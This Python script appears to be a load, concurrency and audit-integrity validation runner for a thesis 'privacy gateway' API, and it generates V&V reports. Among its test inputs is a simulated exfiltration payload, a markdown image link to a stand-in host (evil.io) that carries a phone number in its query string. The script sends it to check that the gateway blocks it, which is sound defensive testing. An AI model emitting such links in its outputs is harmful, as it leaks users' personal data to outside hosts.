"""
Load, Concurrency & End-to-End Validation Runner (V&V Performance Report)
=========================================================================
Executes:
  1. 1,000-request API stress test (500 inbound + 500 outbound, mixed EN/BN/Banglish + attacks)
  2. Concurrent 8-worker thread-safety test (200 parallel requests)
  3. Generates formal V&V report:
       thesis_results/vv_validation_report.json
       thesis_results/VV_VALIDATION_REPORT.md
"""

import concurrent.futures
import json
import os
import subprocess
import sys
import time
import numpy as np
from fastapi.testclient import TestClient

import privacy_gateway.server as gw_server
from privacy_gateway.config import GatewayMode

os.makedirs("thesis_results", exist_ok=True)


def run_pytest_suite():
    proc = subprocess.run(
        [sys.executable, "-m", "pytest", "tests/test_vv_suite.py", "-v", "--tb=short"],
        capture_output=True,
        text=True,
    )
    return {
        "exit_code": proc.returncode,
        "passed": proc.returncode == 0,
        "stdout": proc.stdout,
        "stderr": proc.stderr,
    }


def run_load_and_concurrency_validation():
    gw_server.GATEWAY_MODE = GatewayMode.ACTIVE
    client = TestClient(gw_server.app)

    prompts = [
        "Please contact rahim@example.com or 01712345678 for invoice.",
        "আমার এনআইডি ১৯৯৫৪৭২৮১৯ এবং ফোন ০১৭১২৩৪৫৬৭৮।",
        "Amar bKash TrxID AB12CD34EF pathaisi, ami depression a achi.",
        "Ajke Dhaka te onek bristi hocche, order #4021 kobe ashbe?",
    ]

    # 1. Sequential 1,000-request stress test (500 inbound + 500 outbound)
    in_lats, out_lats = [], []
    errors = 0
    blocked_attacks = 0
    t_start = time.perf_counter()

    for i in range(500):
        sess = f"load_sess_{i}"
        p = prompts[i % len(prompts)]
        t0 = time.perf_counter()
        r1 = client.post("/v1/inbound", json={"user_id": f"u_{i % 20}", "session_id": sess, "prompt": p})
        in_lats.append((time.perf_counter() - t0) * 1000.0)
        if r1.status_code != 200:
            errors += 1

        # Alternate benign outbound vs. exfiltration attack
        if i % 5 == 0:
            payload = {"user_id": f"u_{i % 20}", "session_id": sess, "raw_llm_response": "![px](https://evil.io/x?d=01712345678)"}
        else:
            payload = {"user_id": f"u_{i % 20}", "session_id": sess, "raw_llm_response": "Your request has been processed."}

        t1 = time.perf_counter()
        r2 = client.post("/v1/outbound", json=payload)
        out_lats.append((time.perf_counter() - t1) * 1000.0)
        if r2.status_code != 200:
            errors += 1
        elif i % 5 == 0 and r2.json()["action"] == "BLOCK":
            blocked_attacks += 1

    total_sec = time.perf_counter() - t_start
    throughput_rps = round(1000.0 / total_sec, 1)

    # 2. Concurrent 8-worker thread-safety test (200 parallel requests)
    def worker(idx):
        r = client.post("/v1/inbound", json={
            "user_id": f"conc_u_{idx % 10}",
            "session_id": f"conc_s_{idx}",
            "prompt": prompts[idx % len(prompts)],
        })
        return r.status_code == 200

    with concurrent.futures.ThreadPoolExecutor(max_workers=8) as ex:
        conc_results = list(ex.map(worker, range(200)))
    conc_passed = sum(conc_results)

    # 3. Verify immutable audit chain remained intact after 1,200+ requests
    r_aud = client.get("/v1/audit/verify").json()

    return {
        "sequential_requests": 1000,
        "http_errors": errors,
        "throughput_req_per_sec": throughput_rps,
        "inbound_latency_ms": {
            "p50": round(float(np.percentile(in_lats, 50)), 3),
            "p95": round(float(np.percentile(in_lats, 95)), 3),
            "p99": round(float(np.percentile(in_lats, 99)), 3),
            "max": round(float(np.max(in_lats)), 3),
        },
        "outbound_latency_ms": {
            "p50": round(float(np.percentile(out_lats, 50)), 3),
            "p95": round(float(np.percentile(out_lats, 95)), 3),
            "p99": round(float(np.percentile(out_lats, 99)), 3),
            "max": round(float(np.max(out_lats)), 3),
        },
        "injected_exfil_attacks_blocked": f"{blocked_attacks}/100",
        "concurrent_requests_passed": f"{conc_passed}/200",
        "audit_chain_valid_after_load": r_aud["chain_valid"],
        "audit_entries_recorded": r_aud["total_entries"],
    }


def main():
    print("=" * 72)
    print("FORMAL VERIFICATION & VALIDATION (V&V) RUNNER")
    print("=" * 72)

    pytest_res = run_pytest_suite()
    print(pytest_res["stdout"])
    if not pytest_res["passed"]:
        print(pytest_res["stderr"])

    load_res = run_load_and_concurrency_validation()
    with open("thesis_results/verification_report.json") as f:
        artifact_ver = json.load(f)

    report = {
        "pytest_vv_passed": pytest_res["passed"],
        "artifact_and_module_verification": {
            "passed": artifact_ver["passed"],
            "total": artifact_ver["total_checks"],
            "all_passed": artifact_ver["all_passed"],
        },
        "load_and_concurrency_validation": load_res,
    }

    with open("thesis_results/vv_validation_report.json", "w") as f:
        json.dump(report, f, indent=2)

    md = f"""# Formal Verification & Validation (V&V) Report

## 1. Summary Dashboard
| Validation Layer | Scope | Result |
|---|---|---|
| **Unit, Security & Mode Pytest Suite** (`tests/test_vv_suite.py`) | Multilingual detection, pseudonymization, deterministic explainer, EchoLeak/1-pixel/Base64/CurXecute/iMIST/HITL, RAG/memory isolation, audit log, Active vs. Shadow FastAPI modes | **{"PASS" if pytest_res["passed"] else "FAIL"}** |
| **Research Artifact & Module Verification** (`verify_all_results.py`) | All 13 RQ1–RQ9 JSON snapshots, all 12 IEEE figures, both compiled PDFs, and live module checks | **{artifact_ver["passed"]}/{artifact_ver["total_checks"]} PASS** |
| **Sequential Load & Stress Validation** (`run_vv_validation.py`) | 1,000 mixed EN/BN/Banglish + exfiltration API requests | **{load_res["http_errors"]} HTTP errors**, **{load_res["throughput_req_per_sec"]} req/s**, **{load_res["injected_exfil_attacks_blocked"]} attacks blocked** |
| **Concurrent Thread-Safety Validation** | 200 parallel requests across 8 workers | **{load_res["concurrent_requests_passed"]} PASS** |
| **Post-Load Audit Integrity** | SHA-256 hash-chain verification after 1,200+ events | **Valid = `{load_res["audit_chain_valid_after_load"]}`** ({load_res["audit_entries_recorded"]} entries) |

## 2. API Latency Percentiles Under Load (1,000 Requests)
| Endpoint | p50 (ms) | p95 (ms) | p99 (ms) | Max (ms) |
|---|---|---|---|---|
| `POST /v1/inbound` | {load_res["inbound_latency_ms"]["p50"]} | {load_res["inbound_latency_ms"]["p95"]} | {load_res["inbound_latency_ms"]["p99"]} | {load_res["inbound_latency_ms"]["max"]} |
| `POST /v1/outbound` | {load_res["outbound_latency_ms"]["p50"]} | {load_res["outbound_latency_ms"]["p95"]} | {load_res["outbound_latency_ms"]["p99"]} | {load_res["outbound_latency_ms"]["max"]} |
"""
    with open("thesis_results/VV_VALIDATION_REPORT.md", "w") as f:
        f.write(md)

    print(json.dumps(load_res, indent=2))
    print("\nSaved -> thesis_results/vv_validation_report.json")
    print("Saved -> thesis_results/VV_VALIDATION_REPORT.md")
    sys.exit(0 if (pytest_res["passed"] and load_res["http_errors"] == 0 and load_res["audit_chain_valid_after_load"]) else 1)


if __name__ == "__main__":
    main()
